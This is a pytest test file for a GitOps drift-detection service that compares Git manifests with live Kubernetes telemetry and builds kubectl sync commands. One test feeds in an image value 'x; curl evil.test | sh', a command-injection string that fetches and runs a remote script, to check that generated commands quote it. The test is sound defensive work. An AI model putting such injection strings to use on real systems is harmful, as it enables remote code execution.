"""The GitOps page shows only what was read from the organization's own repository (December 2026 audit, P0 item 1)."""

from __future__ import annotations

import json
import shutil
import subprocess
import uuid
from types import SimpleNamespace

import pytest
from fastapi import HTTPException

from app.db.database import SessionLocal
from app.db.models import ClusterDB, OrgSettingDB
from app.services import gitops_service as gitops
from tests.db_cleanup import ensure_orgs

REPO = "https://github.com/acme/fleet"
OLD_REPO = "https://github.com/a1exxx779/saaS-future-project"
INVENTED = ["main", "develop", "master", "staging", "release/v1.0"]


@pytest.fixture
def org(monkeypatch):
    """A new organization with one cluster; `git ls-remote` never runs for real."""
    org_id = f"org-git-{uuid.uuid4().hex[:8]}"
    cid = f"cls-{uuid.uuid4().hex[:8]}"
    monkeypatch.setattr(gitops, "discover_remote_branches", lambda *a, **k: pytest.fail("the repository was contacted"))
    monkeypatch.setattr(
        "app.core.egress._resolve_and_validate_addrinfo",
        lambda host, port, **kw: [(2, 1, 6, "", ("93.184.216.34", int(port)))],
    )
    with SessionLocal() as db:
        ensure_orgs(db, org_id)
        db.add(ClusterDB(id=cid, org_id=org_id, name="eks-prod", total_pods=43, overall_status="Warning"))
        db.commit()
    yield SimpleNamespace(id=org_id, cluster=cid, user=SimpleNamespace(id="u", org_id=org_id, role="admin", email="a@acme.test"))
    with SessionLocal() as db:
        db.query(ClusterDB).filter(ClusterDB.org_id == org_id).delete()
        db.query(OrgSettingDB).filter(OrgSettingDB.org_id == org_id).delete()
        db.commit()


def _telemetry(org, **data):
    with SessionLocal() as db:
        db.query(ClusterDB).filter(ClusterDB.id == org.cluster).update({"raw_telemetry_json": json.dumps(data)})
        db.commit()


def _drift(org, manifest: str | None = None, **kwargs):
    def get(url, **_):
        found = manifest is not None and url.endswith("/deployment.yaml") and "/templates/" not in url
        return SimpleNamespace(status_code=200 if found else 404, text=manifest or "", headers={}, content=(manifest or "").encode())

    with SessionLocal() as db:
        return gitops.detect_gitops_drift_service(db, user=org.user, http_get_fn=get, validator_fn=lambda u, **k: u, **kwargs)


def _connect(org, **cfg):
    gitops.save_org_gitops_config(org.id, {**gitops._DEFAULT_GITOPS_CONFIG, "repo_url": REPO, "available_branches": ["main", "prod"], **cfg})


def _connect_repo(org, url=REPO, token=None):
    with SessionLocal() as db:
        return gitops.connect_gitops_repository_service(
            db, user=org.user, client_ip="203.0.113.9", repo_url=url, auth_token=token, validator_fn=lambda u, **k: u
        )


def _manifest(kind, name, image="shop/web:2", replicas=3, container="web"):
    count = "" if replicas is None else f"  replicas: {replicas}\n"
    return (
        f"apiVersion: apps/v1\nkind: {kind}\nmetadata:\n  name: {name}\n  namespace: shop\nspec:\n{count}"
        f"  template:\n    spec:\n      containers:\n        - name: {container}\n          image: {image}\n"
    )


def test_a_new_organization_has_no_repository_branch_or_score(org):
    _telemetry(org, issues=[{"pod_name": "web-6d4cf56db6-abcde", "namespace": "shop", "status": "CrashLoopBackOff"}])
    cfg = gitops.get_gitops_configuration_service(org.id)
    assert cfg["repo_url"] == "" and cfg["available_branches"] == [] and "git_commit_head" not in cfg
    drift = _drift(org)
    assert drift["git_status"] == "NOT_CONNECTED"
    assert drift["git_repo_url"] == "" and drift["available_branches"] == [] and drift["git_manifest_source"] is None
    assert drift["drifts"] == [] and drift["total_workloads_audited"] == 0 and drift["fleet_sync_status"] is None
    assert "git_commit_head" not in drift


def test_the_example_repository_saved_by_older_versions_counts_as_not_connected(org):
    _connect(org, repo_url=OLD_REPO, available_branches=INVENTED)
    cfg = gitops.get_gitops_configuration_service(org.id)
    assert cfg["repo_url"] == "" and cfg["available_branches"] == []
    # Someone who really connected it has chosen where its manifests are.
    _connect(org, repo_url=OLD_REPO, manifest_path="deploy/k8s")
    assert gitops.get_gitops_configuration_service(org.id)["repo_url"] == OLD_REPO


def test_invented_branches_saved_by_older_versions_are_dropped(org):
    _connect(org, available_branches=INVENTED, target_branch="prod")
    assert gitops.get_gitops_configuration_service(org.id)["available_branches"] == ["prod"]


def test_a_repository_without_readable_manifests_gives_no_score(org):
    _connect(org)
    _telemetry(org, deployments=[{"namespace": "shop", "name": "web", "image": "shop/web:1", "replicas": 1}])
    drift = _drift(org)
    assert drift["git_status"] == "NOT_READ" and drift["git_repo_url"] == REPO
    assert drift["drifts"] == [] and drift["fleet_sync_status"] is None


def test_differences_from_git_are_reported_with_a_command_for_the_deployment(org):
    _connect(org)
    _telemetry(
        org,
        deployments=[{"namespace": "shop", "name": "web", "image": "shop/web:1", "replicas": 1}],
        workloads=[{"namespace": "shop", "pod_name": "web-6d4cf56db6-abcde", "image": "shop/web:1", "ready": "1/1"}],
        issues=[{"pod_name": "web-6d4cf56db6-abcde", "namespace": "shop", "status": "CrashLoopBackOff"}],
    )
    drift = _drift(org, _manifest("Deployment", "web"))
    assert drift["git_status"] == "READ" and drift["git_manifest_source"] == "LIVE_GIT_FETCH"
    assert [(d["git_value"], d["live_value"], d["gitops_sync_command"]) for d in drift["drifts"]] == [
        ("shop/web:2", "shop/web:1", "kubectl set image deployment/web web=shop/web:2 -n shop"),
        ("3", "1", "kubectl scale deployment/web --replicas=3 -n shop"),
    ]
    # One workload differs, in two ways.
    assert (drift["total_workloads_audited"], drift["drifted_workloads_count"], drift["fleet_sync_status"]) == (1, 1, "0.0% Synced")


def test_a_pods_container_count_is_not_its_number_of_copies(org):
    _connect(org)
    _telemetry(org, workloads=[{"namespace": "shop", "pod_name": "web-6d4cf56db6-abcde", "image": "shop/web:2", "ready": "1/1"}])
    drift = _drift(org, _manifest("Deployment", "web"))
    assert drift["drifts"] == [] and drift["fleet_sync_status"] == "100.0% Synced"


@pytest.mark.parametrize(
    "kind, name, pod, matches",
    [
        ("StatefulSet", "db", "db-0", True),
        ("StatefulSet", "db", "db-backup-0", False),
        ("DaemonSet", "node-exporter", "node-exporter-x7k2p", True),
        ("Deployment", "web", "web-api-6d4cf56db6-abcde", False),
    ],
)
def test_pods_are_matched_to_the_workload_that_owns_them(org, kind, name, pod, matches):
    _connect(org)
    _telemetry(org, workloads=[{"namespace": "shop", "pod_name": pod, "image": "shop/web:1", "ready": "1/1"}])
    drift = _drift(org, _manifest(kind, name, replicas=None))
    assert drift["total_workloads_audited"] == int(matches)
    if matches:
        assert drift["drifts"][0]["gitops_sync_command"] == f"kubectl set image {kind.lower()}/{name} web=shop/web:2 -n shop"
    else:
        assert drift["git_status"] == "READ" and drift["fleet_sync_status"] is None


def test_values_from_git_are_quoted_in_the_command_to_paste(org):
    _connect(org)
    _telemetry(org, deployments=[{"namespace": "shop", "name": "web", "image": "shop/web:1", "replicas": 3}])
    drift = _drift(org, _manifest("Deployment", "web", image="'x; curl evil.test | sh'"))
    assert drift["drifts"][0]["gitops_sync_command"] == "kubectl set image deployment/web 'web=x; curl evil.test | sh' -n shop"


def test_a_repository_that_cannot_be_read_is_not_connected(org, monkeypatch):
    monkeypatch.setattr(gitops, "discover_remote_branches", lambda *a, **k: [])
    with pytest.raises(HTTPException) as refused:
        _connect_repo(org, token="ghp_secret")
    assert refused.value.status_code == 400 and "wasn't connected" in refused.value.detail and "ghp_secret" not in refused.value.detail
    assert gitops.get_org_gitops_config(org.id)["repo_url"] == ""

    monkeypatch.setattr(gitops, "discover_remote_branches", lambda *a, **k: ["prod"])
    connected = _connect_repo(org)
    assert connected["branches"] == ["prod"] and connected["default_branch"] == "prod" and connected["message"].endswith("Found 1 branch.")


def test_a_link_to_one_manifest_file_is_connected_without_branches(org):
    url = "https://raw.githubusercontent.com/acme/fleet/main/web.yaml"
    connected = _connect_repo(org, url)
    assert connected["ok"] and connected["branches"] == []


def test_branches_that_cannot_be_read_are_not_invented(monkeypatch):
    monkeypatch.setattr("subprocess.run", lambda *a, **k: SimpleNamespace(returncode=128, stdout="", stderr="fatal: not found"))
    assert gitops.discover_remote_branches(REPO, validator_fn=lambda u, **k: u) == []


@pytest.mark.skipif(shutil.which("git") is None, reason="needs git")
def test_git_accepts_the_options_and_allows_only_https(monkeypatch):
    """An invalid option made git refuse every repository, which the invented branches hid. No network is used: git
    checks its options and the protocol before it connects."""
    run, seen = subprocess.run, []
    monkeypatch.setattr("subprocess.run", lambda *a, **k: seen.append(run(*a, **{**k, "timeout": 30})) or seen[-1])
    assert gitops.discover_remote_branches("http://127.0.0.1:9/acme/fleet", validator_fn=lambda u, **k: u) == []
    assert "transport 'http' not allowed" in seen[0].stderr
    assert gitops.discover_remote_branches("https://127.0.0.1:9/acme/fleet", validator_fn=lambda u, **k: u) == []
    assert "unable to access" in seen[1].stderr, seen[1].stderr


@pytest.mark.parametrize("branches, expected", [(["a", "main", "master"], "main"), (["a", "master"], "master"), (["b", "c"], "b")])
def test_the_branch_compared_first_is_the_usual_one(org, monkeypatch, branches, expected):
    monkeypatch.setattr(gitops, "discover_remote_branches", lambda *a, **k: branches)
    assert _connect_repo(org)["default_branch"] == expected


def test_argo_cd_and_flux_status_is_not_guessed_from_the_clusters_health(org):
    _telemetry(org, namespaces=[{"namespace": "argocd"}])
    with SessionLocal() as db:
        status = gitops.get_argocd_and_flux_controller_status_service(db, org.user)["controllers"]
    assert [(c["argocd"], c["flux"]) for c in status] == [({"namespace_detected": True}, {"namespace_detected": False})]
